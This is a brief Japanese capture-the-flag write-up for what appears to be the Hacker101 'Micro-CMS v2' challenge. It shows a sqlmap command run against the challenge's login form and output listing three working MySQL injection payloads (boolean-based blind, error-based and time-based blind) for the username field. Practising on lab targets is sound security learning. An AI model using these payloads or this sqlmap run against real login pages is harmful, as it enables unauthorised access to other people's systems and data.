# Micro-CMS v2

## login画面

ユーザー/パスワードがわからない。

SQLiで攻撃できないsqlmapで調べる。

```bash
$ sqlmap --url http://35.227.24.107/1ad67d1019/login --data="username=aaa&password=bbb"

---
Parameter: username (POST)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause (NOT - MySQL comment)
    Payload: username=aaa' OR NOT 4252=4252#&password=bbb

    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: username=aaa' AND (SELECT 4097 FROM(SELECT COUNT(*),CONCAT(0x716b6b6a71,(SELECT (ELT(4097=4097,1))),0x716a716a71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)-- pZxg&password=bbb

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: username=aaa' AND (SELECT 7168 FROM (SELECT(SLEEP(5)))LVjk)-- fuqG&password=bbb
---
```

